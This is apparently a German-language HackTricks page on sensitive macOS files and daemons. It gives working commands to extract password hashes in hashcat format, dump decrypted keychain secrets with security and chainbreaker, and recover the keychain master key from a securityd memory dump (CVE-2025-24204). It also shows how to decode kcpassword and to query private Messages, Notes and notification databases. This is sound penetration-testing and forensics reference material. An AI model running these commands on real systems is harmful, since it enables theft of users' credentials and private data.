# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Sensible Speicherorte und interessante Daemons unter macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Passwörter

### <span class="translation-source-anchor" id="shadow-passwords"></span>Shadow-Passwörter

Das Shadow-Passwort wird zusammen mit der Benutzerkonfiguration in Plists unter **`/var/db/dslocal/nodes/Default/users/`** gespeichert.\
Mit der folgenden Einzeile lassen sich **alle Informationen zu den Benutzern** (einschließlich Hash-Informationen) ausgeben:

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Skripte wie dieses**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) oder [**dieses**](https://github.com/octomagon/davegrohl.git) können verwendet werden, um den Hash in das **hashcat** -**Format** umzuwandeln.

Eine alternative Einzeile, die die Zugangsdaten aller Nicht-Dienstkonten im hashcat-Format `-m 7100` (macOS PBKDF2-SHA512) ausgibt:

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Eine weitere Möglichkeit, den `ShadowHashData` eines Benutzers abzurufen, ist die Verwendung von `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Kopierte ShadowHashData unter Linux umwandeln

Wenn das Attribut auf einen Linux-Rechner zum Knacken von Passwörtern kopiert wurde, speichere **nur seine hexadezimalen Bytes** (nicht die Bezeichnung `ShadowHashData:`) in `shadowhash.hex`. Unter Ubuntu wandelt `libplist-utils` die dekodierte binäre Plist ohne das macOS-Programm `plutil` in lesbares XML um.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Verwende im XML `iterations` sowie den Base64-kodierten `salt` und die `entropy` aus **`SALTED-SHA512-PBKDF2`**, nicht den separaten SRP-Verifikator. Setze `salt_b64` und `entropy_b64` auf den jeweiligen XML-Inhalt `<data>`. Dekodiere sie in Hex und erstelle eine Zeile wie `$ml$<iterations>$<salt_hex>$<entropy_hex>` für den Hashcat-Modus `7100`. Dies ist ein Offline-Raten nach dem privilegierten Abruf des Hashes und keine Methode für den Erstzugriff oder eine Privilegienausweitung.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Diese Datei wird **nur verwendet** , wenn die System-ID im **Einzelbenutzermodus** ausgeführt wird (also nicht sehr häufig).

### <span class="translation-source-anchor" id="keychain-dump"></span>Schlüsselbund-Dump

Beachte, dass bei Verwendung des security-Binärprogramms zum **Ausgeben der entschlüsselten Passwörter** mehrere Aufforderungen den Benutzer bitten, diesen Vorgang zu erlauben.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Unter aktuellen macOS-Versionen sind die interessantesten Speicherdateien in der Regel **`~/Library/Keychains/login.keychain-db`** und **`/Library/Keychains/System.keychain`**. Sie basieren auf SQLite-Dateien, der Zugriff auf Klartext wird jedoch weiterhin von **`securityd`** vermittelt: Der Diebstahl der rohen Datenbank liefert hauptsächlich Metadaten und verschlüsselte Blobs, sofern nicht auch das Benutzerpasswort, `SystemKey` oder ein im Arbeitsspeicher befindlicher Hauptschlüssel wiederhergestellt wird.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Ausgehend von diesem Kommentar [juuso/keychaindump#10 (Kommentar)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) scheinen diese Tools unter Big Sur nicht mehr zu funktionieren.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Überblick zu Keychaindump

Ein Tool namens **keychaindump** wurde entwickelt, um Passwörter aus macOS-Schlüsselbunden zu extrahieren. Wie eine [Diskussion](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760) zeigt, funktioniert es auf neueren macOS-Versionen wie Big Sur jedoch nur eingeschränkt. Für die Verwendung von **keychaindump** muss der Angreifer Zugriff erlangen und seine Privilegien bis auf **root** ausweiten. Das Tool nutzt die Tatsache aus, dass der Schlüsselbund aus Gründen der Benutzerfreundlichkeit nach der Benutzeranmeldung standardmäßig entsperrt ist. Dadurch können Anwendungen darauf zugreifen, ohne wiederholt das Passwort des Benutzers abfragen zu müssen. Wenn ein Benutzer seinen Schlüsselbund jedoch nach jeder Verwendung sperren lässt, ist **keychaindump** wirkungslos.

**Keychaindump** zielt auf einen bestimmten Prozess namens **securityd** ab, den Apple als Daemon für Autorisierungs- und kryptografische Vorgänge beschreibt und der für den Zugriff auf den Schlüsselbund entscheidend ist. Bei der Extraktion wird ein **Hauptschlüssel** ermittelt, der aus dem Anmeldepasswort des Benutzers abgeleitet wird. Dieser Schlüssel ist erforderlich, um die Schlüsselbunddatei zu lesen. Um den **Hauptschlüssel** zu finden, durchsucht **keychaindump** mit dem Befehl `vmmap` den Speicher-Heap von **securityd** nach möglichen Schlüsseln in Bereichen, die als `MALLOC_TINY` gekennzeichnet sind. Mit dem folgenden Befehl lassen sich diese Speicherbereiche untersuchen:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Nachdem mögliche Hauptschlüssel ermittelt wurden, durchsucht **keychaindump** die Heaps nach einem bestimmten Muster (`0x0000000000000018`), das auf einen möglichen Hauptschlüssel hinweist. Um diesen Schlüssel verwenden zu können, sind weitere Schritte erforderlich, darunter die Entschleierung, wie im Quellcode von **keychaindump** beschrieben. Analysten, die sich mit diesem Bereich befassen, sollten beachten, dass die für die Entschlüsselung des Schlüsselbunds entscheidenden Daten im Speicher des Prozesses **securityd** abgelegt sind. Ein Beispiel für einen Befehl zum Ausführen von **keychaindump** :

```bash
sudo ./keychaindump
```

### Chainbreaker

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) kann auf forensisch einwandfreie Weise die folgenden Arten von Informationen aus einem macOS-Schlüsselbund extrahieren:

- Gehashtes Schlüsselbundpasswort, geeignet zum Knacken mit [hashcat](https://hashcat.net/hashcat/) oder [John the Ripper](https://www.openwall.com/john/)
- Internetpasswörter
- Allgemeine Passwörter
- Private Schlüssel
- Öffentliche Schlüssel
- X.509-Zertifikate
- Sichere Notizen
- AppleShare-Passwörter

Wenn das Passwort zum Entsperren des Schlüsselbunds, ein mit [volafox](https://github.com/n0fate/volafox) oder [volatility](https://github.com/volatilityfoundation/volatility) ermittelter Hauptschlüssel oder eine Entsperrdatei wie SystemKey vorliegt, kann Chainbreaker auch Passwörter im Klartext ausgeben.

Ohne eine dieser Methoden zum Entsperren des Schlüsselbunds zeigt Chainbreaker alle anderen verfügbaren Informationen an.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Schlüsselbundschlüssel ausgeben**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Schlüsselbundschlüssel mit SystemKey und Passwörtern ausgeben**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Schlüsselbundschlüssel mit Passwörtern ausgeben, indem der Hash geknackt wird**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Schlüsselbundschlüssel mit einem Speicherauszug (einschließlich Passwörtern) auslesen**

[Führen Sie diese Schritte aus](../index.html#dumping-memory-with-osxpmem), um einen **Speicherauszug** zu erstellen

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Schlüsselbundschlüssel mit dem Passwort des Benutzers auslesen**

Wenn Sie das Passwort des Benutzers kennen, können Sie damit **die Schlüsselbunde des Benutzers auslesen und entschlüsseln**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Hauptschlüssel des Schlüsselbunds über die `gcore`-Berechtigung (CVE-2025-24204)

macOS 15.0 (Sequoia) wurde mit `/usr/bin/gcore` ausgeliefert, das über die Berechtigung **`com.apple.system-task-ports.read`** verfügte. Dadurch konnte jeder lokale Administrator (oder jede bösartige signierte App) **den Arbeitsspeicher beliebiger Prozesse auslesen, selbst wenn SIP/TCC aktiviert war**. Das Auslesen von `securityd` legt den **Hauptschlüssel des Schlüsselbunds** im Klartext offen und ermöglicht es, `login.keychain-db` ohne das Benutzerpasswort zu entschlüsseln.<sup>[[1]](#references)</sup>

**Schnelle Reproduktion auf verwundbaren Builds (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Übergeben Sie den extrahierten Hex-Schlüssel an Chainbreaker (`--key <hex>`), um den Anmelde-Schlüsselbund zu entschlüsseln. Apple hat die Berechtigung in **macOS 15.3+** entfernt. Daher funktioniert dies nur auf ungepatchten Sequoia-Versionen oder Systemen, auf denen die anfällige Binärdatei noch vorhanden ist.

### kcpassword

Die Datei **kcpassword** enthält das **Anmeldepasswort des Benutzers**, allerdings nur, wenn der Systembesitzer **die automatische Anmeldung aktiviert** hat. Der Benutzer wird dann automatisch angemeldet, ohne nach einem Passwort gefragt zu werden (was nicht besonders sicher ist).

Das Passwort wird in der Datei **`/etc/kcpassword`** gespeichert und mit dem Schlüssel **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`** XOR-verknüpft. Ist das Passwort des Benutzers länger als der Schlüssel, wird der Schlüssel wiederverwendet.\
Dadurch lässt sich das Passwort recht einfach wiederherstellen, zum Beispiel mit Skripten wie [**diesem**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Interessante Informationen in Datenbanken

### <span class="translation-source-anchor" id="messages"></span>Nachrichten

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Mitteilungen

Vor **Sequoia** befindet sich der Speicher des Mitteilungszentrums normalerweise unter **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Ab **Sequoia+** hat Apple ihn in den durch TCC geschützten Gruppencontainer **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`** verschoben.

Die meisten interessanten Informationen sind in **blob** -Spalten gespeichert. Daher müssen Sie diese Inhalte extrahieren und in ein menschenlesbares Format umwandeln (`plutil -p -`, `strings` oder einen kleinen Parser). Beispiele für eine schnelle Triage:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Aktuelle Datenschutzprobleme (NotificationCenter-Datenbank)

- In macOS **14.7–15.1** speicherte Apple Bannerinhalte ohne angemessene Schwärzung in der SQLite-Datenbank `db2/db`. Die CVEs **CVE-2024-44292/44293/40838/54504** ermöglichten es jedem lokalen Benutzer, den Text der Mitteilungen anderer Benutzer allein durch Öffnen der Datenbank zu lesen (ohne TCC-Abfrage).<sup>[[3]](#references)</sup>
- Apple hat dieses Problem behoben, indem die Datenbank in `group.com.apple.usernoted` verschoben und in neueren Sequoia-Versionen durch TCC geschützt wurde. Auf aktuellen Systemen benötigen Sie daher normalerweise den richtigen Benutzerkontext oder eine TCC-Umgehung, um sie zu lesen.<sup>[[4]](#references)</sup>
- Kopieren Sie auf älteren Endpunkten die Dateien `db`, `db-wal` und `db-shm` zusammen, bevor Sie das System aktualisieren oder neu starten, wenn Sie die Artefakte erhalten möchten.

### <span class="translation-source-anchor" id="notes"></span>Hinweise

Die **Notizen** der Benutzer finden sich unter `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Wenn die obige Ein-Zeilen-Ausgabe zu viele Informationen liefert, exportieren Sie `ZICNOTEDATA.ZDATA`, entpacken Sie die gzip-Datei und analysieren Sie das protobuf: Das ist in der Regel zuverlässiger, als `strings` direkt auf der SQLite-Datei auszuführen.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Hintergrundaufgaben / Anmeldeobjekte

Seit **Ventura** werden vom Benutzer genehmigte Anmeldeobjekte und mehrere Hintergrundaufgaben in **BTM** -Speichern wie **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** und dem versionierten Systemcache **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`** erfasst.

Diese Dateien sind nützlich, um schnell Persistenzmechanismen, Hilfsprogramme und einige von MDM verwaltete Hintergrundobjekte zu identifizieren:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Informationen zu Persistenzmechanismen und den Interna von BTM finden Sie auf der Seite [zu Autostart-Orten](../../macos-auto-start-locations.md#login-items) und in den [Notizen zur Verwaltung von Hintergrundaufgaben](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Einstellungen

Unter macOS befinden sich die Einstellungen von Apps in **`$HOME/Library/Preferences`** , unter iOS in `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Unter macOS kann das CLI-Tool **`defaults`** verwendet werden, um die **Einstellungsdatei zu ändern**.

**`/usr/sbin/cfprefsd`** beansprucht die XPC-Dienste `com.apple.cfprefsd.daemon` und `com.apple.cfprefsd.agent` und kann aufgerufen werden, um Aktionen wie das Ändern von Einstellungen auszuführen.

## OpenDirectory permissions.plist

Die Datei `/System/Library/OpenDirectory/permissions.plist` enthält Berechtigungen, die auf Knotenattribute angewendet werden, und ist durch SIP geschützt.\
Diese Datei gewährt bestimmten Benutzern anhand ihrer UUID (nicht ihrer UID) Berechtigungen, damit sie auf bestimmte sensible Informationen wie `ShadowHashData`, `HeimdalSRPKey` und `KerberosKeys` zugreifen können:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Systembenachrichtigungen

### <span class="translation-source-anchor" id="darwin-notifications"></span>Darwin-Benachrichtigungen

Der Hauptdaemon für Benachrichtigungen ist **`/usr/sbin/notifyd`**. Um Benachrichtigungen zu empfangen, müssen sich Clients über den Mach-Port `com.apple.system.notification_center` registrieren (prüfen Sie ihn mit `sudo lsmp -p <pid notifyd>`). Der Daemon lässt sich über die Datei `/etc/notify.conf` konfigurieren.

Die für Benachrichtigungen verwendeten Namen sind eindeutige Reverse-DNS-Bezeichnungen. Wird eine Benachrichtigung an einen dieser Namen gesendet, empfangen sie die Clients, die angegeben haben, sie verarbeiten zu können.

Der aktuelle Status lässt sich ausgeben (und alle Namen lassen sich anzeigen), indem das Signal SIGUSR2 an den Prozess notifyd gesendet und die erzeugte Datei ausgelesen wird: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Verteilte Mitteilungszentrale

Die **Verteilte Mitteilungszentrale** , deren Hauptprogrammdatei **`/usr/sbin/distnoted`** ist, bietet eine weitere Möglichkeit, Benachrichtigungen zu senden. Sie stellt einige XPC-Dienste bereit und führt Prüfungen durch, um Clients zu verifizieren.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Apple-Push-Benachrichtigungen (APN)

In diesem Fall können Anwendungen sich für **Themen** registrieren. Der Client generiert ein Token, indem er über **`apsd`** eine Verbindung zu den Servern von Apple herstellt.\
Dann haben auch die Anbieter ein Token generiert und können sich mit den Servern von Apple verbinden, um Nachrichten an die Clients zu senden. Diese Nachrichten werden lokal von **`apsd`** empfangen, das die Mitteilung an die darauf wartende Anwendung weiterleitet.

Die Einstellungen befinden sich in `/Library/Preferences/com.apple.apsd.plist`.

In macOS befindet sich eine lokale Nachrichtendatenbank unter `/Library/Application\ Support/ApplePushService/aps.db` und in iOS unter `/var/mobile/Library/ApplePushService`. Sie enthält drei Tabellen: `incoming_messages`, `outgoing_messages` und `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Informationen über den Daemon und die Verbindungen lassen sich auch mit folgendem Befehl abrufen:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Benutzerbenachrichtigungen

Dies sind Benachrichtigungen, die der Benutzer auf dem Bildschirm sehen soll:

- **`CFUserNotification`**: Diese API bietet eine Möglichkeit, ein Pop-up mit einer Nachricht auf dem Bildschirm anzuzeigen.
- **Das Bulletin Board**: In iOS wird ein Banner angezeigt, das verschwindet und im Mitteilungscenter gespeichert wird.
- **`NSUserNotificationCenter`**: Der veraltete Mitteilungscenter-Dienst unter macOS. Bei älteren Versionen befindet sich die Datenbank üblicherweise unter `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; ab Sequoia wurde sie nach `~/Library/Group Containers/group.com.apple.usernoted/db2/db` verschoben.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HelpNetSecurity – Die macOS-gcore-Berechtigung ermöglichte das Extrahieren des Keychain-Masterschlüssels (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Apple Platform Security – Schutz von Keychain-Daten](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Offenlegung der Notification-Center-SQLite-Datenbank (CVE-2024-44292 u. a.)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple geht Datenschutzbedenken bezüglich der Notification-Center-Datenbank in macOS Sequoia an](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Passwort-Cracking unter macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashcat-Beispiel-Hashes – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
